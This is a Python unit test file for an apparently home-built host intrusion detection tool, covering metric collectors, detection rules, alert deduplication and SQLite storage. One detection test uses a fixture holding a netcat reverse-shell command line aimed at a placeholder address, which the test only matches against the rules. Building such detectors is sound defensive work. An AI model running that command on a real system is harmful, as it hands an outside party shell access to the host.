"""Unit tests for KIDS (collectors, detection engine, and SQLite storage)."""

from __future__ import annotations

import tempfile
import unittest
from datetime import UTC, datetime
from pathlib import Path

import pandas as pd

from database import AlertStorage
from detector import AlertDeduplicator, DetectionEngine, load_rules_config
from monitor import (
    ATTACK_SCENARIOS,
    BENIGN_PROCESS_NAMES,
    CSVReplayCollector,
    LiveHostCollector,
    SimulationCollector,
    clamp,
    format_duration,
)


def _make_metrics(**overrides):
    base = {
        "timestamp": datetime(2026, 12, 20, 12, 0, 0, tzinfo=UTC),
        "source_mode": "Simulated / Demo",
        "cpu": 30.0,
        "memory": 50.0,
        "net_rx": 120.0,
        "net_tx": 70.0,
        "disk": 35.0,
        "proc_count": 90,
        "processes": [],
        "attack_simulated": False,
    }
    base.update(overrides)
    return base


class TestMonitor(unittest.TestCase):
    def test_clamp_and_duration(self) -> None:
        self.assertEqual(clamp(-5.0, 0.0, 100.0), 0.0)
        self.assertEqual(clamp(125.0, 0.0, 100.0), 100.0)
        self.assertEqual(clamp(42.5, 0.0, 100.0), 42.5)
        self.assertEqual(format_duration(3661), "01:01:01")
        self.assertEqual(format_duration(90061), "1d 01:01:01")

    def test_simulation_normal_mode_excludes_attack_binaries(self) -> None:
        attack_names = {s["process"] for s in ATTACK_SCENARIOS}
        self.assertTrue(attack_names.isdisjoint(BENIGN_PROCESS_NAMES))

        collector = SimulationCollector(seed=7)
        for tick in range(50):
            sample = collector.collect(attack_mode=False, tick=tick)
            self.assertGreaterEqual(sample["cpu"], 0.0)
            self.assertLessEqual(sample["cpu"], 100.0)
            self.assertGreaterEqual(sample["memory"], 0.0)
            self.assertLessEqual(sample["memory"], 100.0)
            self.assertGreaterEqual(sample["disk"], 0.0)
            self.assertLessEqual(sample["disk"], 100.0)
            self.assertGreaterEqual(sample["net_rx"], 0.0)
            self.assertGreaterEqual(sample["net_tx"], 0.0)
            self.assertFalse(sample["attack_simulated"])
            for proc in sample["processes"]:
                self.assertNotIn(proc["process"], attack_names)

    def test_simulation_attack_mode_clamps_percentages_and_injects_procs(self) -> None:
        attack_names = {s["process"] for s in ATTACK_SCENARIOS}
        collector = SimulationCollector(seed=11)
        for tick in range(25):
            sample = collector.collect(attack_mode=True, tick=tick)
            self.assertTrue(sample["attack_simulated"])
            for key in ("cpu", "memory", "disk"):
                self.assertGreaterEqual(sample[key], 0.0)
                self.assertLessEqual(sample[key], 100.0)
            seen = {p["process"] for p in sample["processes"]}
            self.assertTrue(seen.intersection(attack_names))

    def test_csv_replay_collector_wraps_and_validates(self) -> None:
        df = pd.DataFrame([
            {"cpu": 20, "memory": 40, "net_rx": 100, "net_tx": 50, "disk": 30, "label": 0},
            {"cpu": 110, "memory": 90, "net_rx": -10, "net_tx": 600, "disk": 95, "label": 1},
        ])
        replay = CSVReplayCollector(df)
        first = replay.collect()
        second = replay.collect()
        third = replay.collect()
        self.assertEqual(first["replay_row"], 1)
        self.assertEqual(second["cpu"], 100.0)
        self.assertEqual(second["net_rx"], 0.0)
        self.assertEqual(second["ground_truth_label"], 1)
        self.assertEqual(third["replay_row"], 1)

        with self.assertRaises(ValueError):
            CSVReplayCollector(pd.DataFrame([{"cpu": 10}]))

    def test_live_host_collector_smoke(self) -> None:
        collector = LiveHostCollector(top_processes=5)
        sample = collector.collect(attack_mode=False, tick=0)
        self.assertEqual(sample["source_mode"], "Live Host (psutil)")
        self.assertGreaterEqual(sample["cpu"], 0.0)
        self.assertLessEqual(sample["cpu"], 100.0)
        self.assertGreater(sample["proc_count"], 0)
        self.assertLessEqual(len(sample["processes"]), 5)


class TestDetector(unittest.TestCase):
    def setUp(self) -> None:
        self.cfg = load_rules_config()
        self.engine = DetectionEngine(self.cfg)

    def test_normal_simulation_never_triggers_process_watch(self) -> None:
        collector = SimulationCollector(seed=123)
        for tick in range(40):
            sample = collector.collect(attack_mode=False, tick=tick)
            alerts = self.engine.detect(sample)
            proc_rules = [
                a for a in alerts
                if a["rule"] in ("process-watch", "cmdline-pattern", "process-lineage")
            ]
            self.assertEqual(proc_rules, [], f"Unexpected process alert on tick {tick}: {proc_rules}")

    def test_net_rx_threshold_uses_kbs_unit(self) -> None:
        alerts = self.engine.detect(_make_metrics(net_rx=650.0))
        net_alerts = [a for a in alerts if a["rule"] == "threshold" and a["metric"] == "NET_RX"]
        self.assertEqual(len(net_alerts), 1)
        self.assertEqual(net_alerts[0]["level"], "WARNING")
        self.assertIn("KB/s", net_alerts[0]["message"])
        self.assertNotIn("%", net_alerts[0]["message"])

    def test_cmdline_and_lineage_detection(self) -> None:
        procs = [
            {
                "process": "nc",
                "pid": 4321,
                "parent": "nginx",
                "user": "www-data",
                "cpu_%": 12.0,
                "mem_%": 2.0,
                "status": "running",
                "cmdline": "nc -e /bin/sh 198.51.100.1 4444",
                "simulated": False,
            },
            {
                "process": "perl",
                "pid": 5555,
                "parent": "systemd",
                "user": "daemon",
                "cpu_%": 1.0,
                "mem_%": 0.5,
                "status": "running",
                "cmdline": "/usr/bin/perl /usr/share/doc/harmless.pl",
                "simulated": False,
            },
        ]
        alerts = self.engine.detect(_make_metrics(processes=procs))
        rules_hit = {a["rule"] for a in alerts}
        self.assertIn("cmdline-pattern", rules_hit)
        self.assertIn("process-watch", rules_hit)
        self.assertIn("process-lineage", rules_hit)
        perl_alerts = [a for a in alerts if a.get("pid") == 5555]
        self.assertEqual(perl_alerts, [])

    def test_zscore_spike_fires_below_static_threshold(self) -> None:
        for i in range(10):
            cpu = 28.0 + (2.0 if i % 2 == 0 else -2.0)
            self.engine.detect(_make_metrics(cpu=cpu))
        alerts = self.engine.detect(_make_metrics(cpu=60.0))
        z_alerts = [a for a in alerts if a["rule"] == "zscore-spike" and a["metric"] == "CPU"]
        self.assertEqual(len(z_alerts), 1)
        self.assertIn("z=", z_alerts[0]["message"])

    def test_alert_deduplicator_cooldown(self) -> None:
        dedup = AlertDeduplicator(cooldown_seconds=60.0)
        emit1, id1 = dedup.check("threshold:cpu:CRITICAL", now_mono=100.0)
        self.assertTrue(emit1)
        self.assertIsNone(id1)
        dedup.register("threshold:cpu:CRITICAL", alert_id=42, now_mono=100.0)

        emit2, id2 = dedup.check("threshold:cpu:CRITICAL", now_mono=130.0)
        self.assertFalse(emit2)
        self.assertEqual(id2, 42)

        emit3, id3 = dedup.check("threshold:cpu:CRITICAL", now_mono=161.0)
        self.assertTrue(emit3)
        self.assertIsNone(id3)

    def test_live_baseline_calibration_emits_info_alert(self) -> None:
        target = int(self.cfg["general"]["calibration_samples"])
        info_alerts = []
        for i in range(target):
            sample = _make_metrics(
                source_mode="Live Host (psutil)",
                cpu=25.0 + (i % 3),
                memory=78.0 + (i % 2) * 0.5,
            )
            alerts = self.engine.detect(sample)
            info_alerts.extend([a for a in alerts if a["level"] == "INFO"])
        self.assertTrue(self.engine.is_live_calibrated)
        self.assertEqual(len(info_alerts), 1)
        self.assertIn("calibrated", info_alerts[0]["message"].lower())


class TestDatabase(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.db_path = Path(self._tmp.name) / "test_kids.db"
        self.store = AlertStorage(self.db_path)

    def tearDown(self) -> None:
        self.store.close()
        self._tmp.cleanup()

    def test_insert_repeat_query_export_and_clear(self) -> None:
        a1 = self.store.insert_alert({
            "time": "2026-12-20 12:00:00",
            "level": "CRITICAL",
            "metric": "CPU",
            "value": 92.0,
            "message": "CPU high",
            "rule": "threshold",
            "source_mode": "Live Host (psutil)",
            "dedup_key": "threshold:cpu:CRITICAL",
            "pid": 1234,
            "simulated": False,
        })
        self.store.insert_alert({
            "time": "2026-12-20 12:01:00",
            "level": "INFO",
            "metric": "BASELINE",
            "value": 15.0,
            "message": "Calibrated",
            "rule": "system-info",
            "source_mode": "Live Host (psutil)",
            "dedup_key": "system:live-calibrated",
            "pid": None,
            "simulated": False,
        })
        self.store.increment_repeat(a1, "2026-12-20 12:00:15", 95.5)

        counts = self.store.get_alert_counts()
        self.assertEqual(counts, {"TOTAL": 2, "CRITICAL": 1, "WARNING": 0, "INFO": 1})

        crit = self.store.query_alerts(level="CRITICAL", pid=1234)
        self.assertEqual(len(crit), 1)
        self.assertEqual(crit[0]["repeat_count"], 2)
        self.assertEqual(crit[0]["value"], 95.5)
        self.assertEqual(crit[0]["last_seen"], "2026-12-20 12:00:15")

        exported = self.store.export_alerts_df(search="Calibrated")
        self.assertEqual(len(exported), 1)

        self.store.clear_alerts()
        self.assertEqual(self.store.get_alert_counts()["TOTAL"], 0)

    def test_snapshot_round_trip(self) -> None:
        self.store.insert_snapshot({
            "timestamp": datetime(2026, 12, 20, 12, 0, 0, tzinfo=UTC),
            "source_mode": "Simulated / Demo",
            "cpu": 41.2,
            "memory": 58.3,
            "net_rx": 180.4,
            "net_tx": 92.1,
            "disk": 44.0,
            "proc_count": 96,
            "attack_simulated": False,
        })
        df = self.store.get_recent_snapshots(limit=10)
        self.assertEqual(len(df), 1)
        self.assertAlmostEqual(float(df.iloc[0]["net_tx"]), 92.1)


if __name__ == "__main__":
    unittest.main()
